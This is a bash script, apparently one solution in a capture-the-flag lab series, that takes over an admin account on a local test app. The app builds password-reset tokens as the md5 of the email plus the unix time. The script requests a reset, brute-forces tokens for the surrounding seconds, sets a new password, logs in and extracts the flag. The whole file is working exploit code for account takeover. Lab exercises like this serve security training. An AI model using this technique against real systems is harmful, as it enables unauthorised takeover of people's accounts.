#!/usr/bin/env bash
# 29 Predictable reset token from a Kali terminal: token = md5(email + unix time). Request a reset, then try
# md5sum of the few seconds around it.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; E=admin@lab.test
t0=$(date +%s); curl -s -X POST -d "email=$E" $T/reset/request | jq -c .; t1=$(date +%s)
for ts in $(seq $((t0-2)) $((t1+2))); do
  tok=$(echo -n "$E$ts" | md5sum | cut -d' ' -f1)
  code=$(curl -s -o /dev/null -w '%{http_code}' -X POST -d "token=$tok" -d new_password=pwned-123 $T/reset/confirm)
  echo "$ts $tok $code"; [ "$code" = 200 ] && break
done
curl -s -X POST -d "email=$E" -d password=pwned-123 $T/reset/login | tee /tmp/wk/w29; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w29 | head -1)"
